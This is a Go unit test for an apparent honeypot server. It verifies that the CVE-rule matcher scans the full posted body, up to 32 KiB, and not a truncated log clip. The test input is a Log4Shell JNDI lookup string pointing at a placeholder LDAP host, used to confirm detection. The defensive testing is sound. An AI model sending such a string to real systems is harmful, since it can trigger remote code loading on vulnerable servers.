package httpserv

import (
	"bytes"
	"net/http"
	"net/http/httptest"
	"testing"

	"github.com/j-a-r-n-i-s/honeypot/internal/cvematch"
	"github.com/j-a-r-n-i-s/honeypot/internal/queue"
)

// TestMatchCVERulesFullBody32KiB proves server.go's matchCVERules hands the
// matcher the full posted body (up to postBodyLimit / 32 KiB), not the
// 2048-byte raw["body"] log clip. Uses base-rule log4shell needle.
func TestMatchCVERulesFullBody32KiB(t *testing.T) {
	const needle = "${jndi:ldap://x/a}"

	mkReq := func(body []byte) *http.Request {
		req := httptest.NewRequest(http.MethodPost, "/api", bytes.NewReader(body))
		req.Header.Set("Content-Type", "text/plain")
		req.RemoteAddr = "203.0.113.90:4400"
		return req
	}

	// Marker only after byte ~3000, still within 32 KiB → log4shell hit.
	bodyHit := append(bytes.Repeat([]byte("a"), 3000), []byte(needle)...)
	res := matchCVERules(mkReq(bodyHit), bodyHit, false, "")
	if !wiringHitHas(res, "log4shell") {
		t.Fatalf("expected log4shell for marker after 3000 within 32KiB; hits=%v errors=%v",
			wiringHitIDs(res), res.Errors)
	}

	// Body as produced by readLimitedBody: only first 32 KiB, marker starts after that.
	big := append(bytes.Repeat([]byte("b"), postBodyLimit+10), []byte(needle)...)
	posted := big
	if len(posted) > postBodyLimit {
		posted = posted[:postBodyLimit]
	}
	res = matchCVERules(mkReq(posted), posted, false, "")
	if wiringHitHas(res, "log4shell") {
		t.Fatalf("marker past 32KiB must not match; hits=%v", wiringHitIDs(res))
	}

	// Through the real handler: POST deep payload; matcher runs inside handle
	// (results discarded there, but body read + matchCVERules must not panic
	// and detection path stays intact). Also call matchCVERules on the same
	// bytes the handler would have read via readLimitedPost.
	var got queue.Event
	s := &Server{Report: func(ev queue.Event) { got = ev }}
	req := httptest.NewRequest(http.MethodPost, "/api", bytes.NewReader(bodyHit))
	req.Header.Set("Content-Type", "text/plain")
	req.RemoteAddr = "203.0.113.91:4401"
	s.handle(httptest.NewRecorder(), req)
	if got.EventType == "" {
		t.Fatal("handler did not report an event")
	}
	// Re-read the same way handle does and assert matcher sees log4shell.
	req2 := httptest.NewRequest(http.MethodPost, "/api", bytes.NewReader(bodyHit))
	req2.Header.Set("Content-Type", "text/plain")
	posted2 := readLimitedPost(req2)
	if len(posted2) < 3000+len(needle) {
		t.Fatalf("readLimitedPost truncated too early: %d", len(posted2))
	}
	res = matchCVERules(req2, posted2, false, "")
	if !wiringHitHas(res, "log4shell") {
		t.Fatalf("handler-path body must yield log4shell; hits=%v", wiringHitIDs(res))
	}
}

func wiringHitHas(res cvematch.Result, id string) bool {
	for _, h := range res.Hits {
		if h.RuleID == id {
			return true
		}
	}
	return false
}

func wiringHitIDs(res cvematch.Result) []string {
	ids := make([]string, len(res.Hits))
	for i, h := range res.Hits {
		ids[i] = h.RuleID
	}
	return ids
}
